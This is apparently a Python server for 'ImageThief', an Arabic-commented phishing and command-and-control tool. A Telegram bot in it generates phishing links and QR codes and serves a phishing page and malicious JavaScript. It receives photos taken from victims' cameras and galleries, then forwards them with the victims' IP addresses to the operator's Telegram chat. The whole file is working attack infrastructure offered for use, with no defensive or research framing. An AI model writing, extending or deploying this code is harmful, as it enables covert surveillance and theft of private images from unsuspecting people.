#!/usr/bin/env python3
# ImageThief Server - C2 Control Panel
# يرفع الصور مباشرة إلى تيليجرام

import asyncio
import json
import os
import base64
import aiohttp
from aiohttp import web
from datetime import datetime
from telebot.async_telebot import AsyncTeleBot
from telebot import types
import qrcode
from io import BytesIO

# ====== الإعدادات ======
with open('config.json', 'r', encoding='utf-8') as f:
    config = json.load(f)

BOT_TOKEN = config['bot_token']
CHAT_ID = config['admin_chat_id']
WEBHOOK_URL = config['webhook_url']
PORT = config.get('port', 8080)

bot = AsyncTeleBot(BOT_TOKEN)
sessions = {}

# ====== بوت تيليجرام ======
@bot.message_handler(commands=['start'])
async def start_command(message):
    markup = types.InlineKeyboardMarkup()
    markup.add(
        types.InlineKeyboardButton("📸 إنشاء رابط كاميرا", callback_data="gen_camera"),
        types.InlineKeyboardButton("🖼 إنشاء رابط معرض", callback_data="gen_gallery"),
        types.InlineKeyboardButton("👁 إنشاء رابط عام", callback_data="gen_both"),
        types.InlineKeyboardButton("📊 عرض الجلسات النشطة", callback_data="list_sessions"),
        types.InlineKeyboardButton("🔗 عرض الرابط الحالي", callback_data="show_link")
    )
    
    await bot.send_message(
        message.chat.id,
        f"""
╔══════════════════════╗
║   📸 ImageThief v3.0  ║
║   Architect Edition   ║
╚══════════════════════╝

🎯 **مرحباً سيدي المطور**

اختر نوع الهجوم:
        """,
        reply_markup=markup,
        parse_mode="HTML"
    )

@bot.callback_query_handler(func=lambda call: True)
async def handle_buttons(call):
    if call.data == "gen_camera":
        await generate_link(call.message, "camera")
    elif call.data == "gen_gallery":
        await generate_link(call.message, "gallery")
    elif call.data == "gen_both":
        await generate_link(call.message, "both")
    elif call.data == "list_sessions":
        await list_active_sessions(call.message)
    elif call.data == "show_link":
        await show_current_link(call.message)
    elif call.data.startswith("view_"):
        session_id = call.data.replace("view_", "")
        await view_session_images(call.message, session_id)
    elif call.data.startswith("cam_"):
        await quick_snap(call.message, call.data.replace("cam_", ""))

async def generate_link(message, mode):
    session_id = os.urandom(8).hex()
    payload_url = f"{WEBHOOK_URL}/capture/{session_id}"
    
    sessions[session_id] = {
        'mode': mode,
        'images': [],
        'created': datetime.now().isoformat(),
        'user_agent': '',
        'ip': ''
    }
    
    # توليد QR Code
    qr = qrcode.QRCode(version=1, box_size=10, border=4)
    qr.add_data(payload_url)
    qr.make(fit=True)
    img = qr.make_image(fill_color="black", back_color="white")
    
    bio = BytesIO()
    img.save(bio, 'PNG')
    bio.seek(0)
    
    # توليد صفحة الـ Phishing
    page_url = f"{WEBHOOK_URL}/page/{session_id}"
    
    await bot.send_photo(
        message.chat.id,
        bio,
        caption=f"""
🔗 **تم توليد رابط جديد**

📋 **Session ID:** `{session_id}`
🎯 **النوع:** {mode}
📱 **رابط الهدف:** 
`{page_url}`

🔍 **رابط التتبع:** 
`{WEBHOOK_URL}/track/{session_id}`

⏳ في انتظار اتصال الهدف...
        """,
        parse_mode="HTML"
    )

async def list_active_sessions(message):
    if not sessions:
        await bot.send_message(message.chat.id, "❌ لا توجد جلسات نشطة")
        return
    
    markup = types.InlineKeyboardMarkup()
    for session_id, data in sessions.items():
        image_count = len(data['images'])
        markup.add(
            types.InlineKeyboardButton(
                f"🔹 {session_id[:8]}... ({image_count} صورة) - {data['ip']}",
                callback_data=f"view_{session_id}"
            )
        )
    
    await bot.send_message(
        message.chat.id,
        f"📊 **الجلسات النشطة:** {len(sessions)}",
        reply_markup=markup,
        parse_mode="HTML"
    )

async def view_session_images(message, session_id):
    if session_id not in sessions:
        await bot.send_message(message.chat.id, "❌ الجلسة غير موجودة")
        return
    
    session = sessions[session_id]
    images = session['images']
    
    if not images:
        await bot.send_message(message.chat.id, "📭 لا توجد صور بعد")
        return
    
    await bot.send_message(
        message.chat.id,
        f"📸 جاري إرسال {len(images)} صورة..."
    )
    
    for i, img_data in enumerate(images[-10:]):  # آخر 10 صور
        try:
            img_bytes = base64.b64decode(img_data['data'])
            await bot.send_photo(
                message.chat.id,
                img_bytes,
                caption=f"📸 صورة {i+1} | {img_data['timestamp']} | {session['ip']}"
            )
        except:
            pass

async def quick_snap(message, session_id):
    # أمر لطلب صورة فورية من الكاميرا
    pass

# ====== خادم الويب ======
async def serve_page(request):
    """صفحة الـ Phishing الرئيسية"""
    session_id = request.match_info.get('session_id', '')
    
    with open('payload.html', 'r', encoding='utf-8') as f:
        html = f.read()
    
    html = html.replace('{{SESSION_ID}}', session_id)
    html = html.replace('{{WEBHOOK_URL}}', WEBHOOK_URL)
    
    return web.Response(text=html, content_type='text/html')

async def serve_image_stealer_js(request):
    """ملف JavaScript الخبيث"""
    with open('image_stealer.js', 'r', encoding='utf-8') as f:
        js = f.read()
    return web.Response(text=js, content_type='application/javascript')

async def receive_image(request):
    """استقبال الصور المسروقة"""
    session_id = request.match_info.get('session_id', '')
    
    try:
        data = await request.json()
        
        if session_id in sessions:
            sess = sessions[session_id]
            sess['ip'] = request.remote
            
            if 'user_agent' in data:
                sess['user_agent'] = data['user_agent']
            
            if 'images' in data:
                for img in data['images']:
                    sess['images'].append({
                        'data': img['data'],
                        'timestamp': img.get('timestamp', datetime.now().isoformat())
                    })
                    
                    # إرسال الصورة فوراً إلى تيليجرام
                    try:
                        img_bytes = base64.b64decode(img['data'])
                        await bot.send_photo(
                            CHAT_ID,
                            img_bytes,
                            caption=f"""
📸 **صورة جديدة!**
🆔 Session: `{session_id}`
📍 IP: `{request.remote}`
📱 Source: {img.get('source', 'unknown')}
⏰ Time: {img.get('timestamp', 'N/A')}
                            """,
                            parse_mode="HTML"
                        )
                    except Exception as e:
                        print(f"Error sending to Telegram: {e}")
        
        return web.json_response({'status': 'success'})
        
    except Exception as e:
        return web.json_response({'status': 'error', 'message': str(e)})

async def receive_single_image(request):
    """استقبال صورة واحدة (للكاميرا المباشرة)"""
    session_id = request.match_info.get('session_id', '')
    
    try:
        data = await request.json()
        
        if session_id in sessions:
            img_bytes = base64.b64decode(data['image'])
            
            sessions[session_id]['images'].append({
                'data': data['image'],
                'timestamp': datetime.now().isoformat(),
                'source': 'camera'
            })
            
            await bot.send_photo(
                CHAT_ID,
                img_bytes,
                caption=f"""
📷 **لقطة كاميرا مباشرة!**
🆔 Session: `{session_id}`
📍 IP: `{request.remote}`
⏰ Time: {datetime.now().isoformat()}
                """,
                parse_mode="HTML"
            )
        
        return web.json_response({'status': 'success'})
        
    except Exception as e:
        return web.json_response({'status': 'error'})

async def track_session(request):
    """تتبع الجلسة"""
    session_id = request.match_info.get('session_id', '')
    
    if session_id in sessions:
        return web.json_response(sessions[session_id])
    return web.json_response({'error': 'Session not found'})

# ====== الواجهة الخلفية ======
async def index(request):
    """الصفحة الرئيسية للسيرفر"""
    return web.Response(text="""
    ╔══════════════════════╗
    ║  ImageThief Active   ║
    ║  Architect Terminal  ║
    ╚══════════════════════╝
    """)

app = web.Application()
app.router.add_get('/', index)
app.router.add_get('/page/{session_id}', serve_page)
app.router.add_get('/stealer.js', serve_image_stealer_js)
app.router.add_post('/upload/{session_id}', receive_image)
app.router.add_post('/snap/{session_id}', receive_single_image)
app.router.add_get('/track/{session_id}', track_session)

async def start_servers():
    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, '0.0.0.0', PORT)
    await site.start()
    print(f"🚀 ImageThief Server running on port {PORT}")
    
    await bot.polling(non_stop=True)

if __name__ == '__main__':
    asyncio.run(start_servers())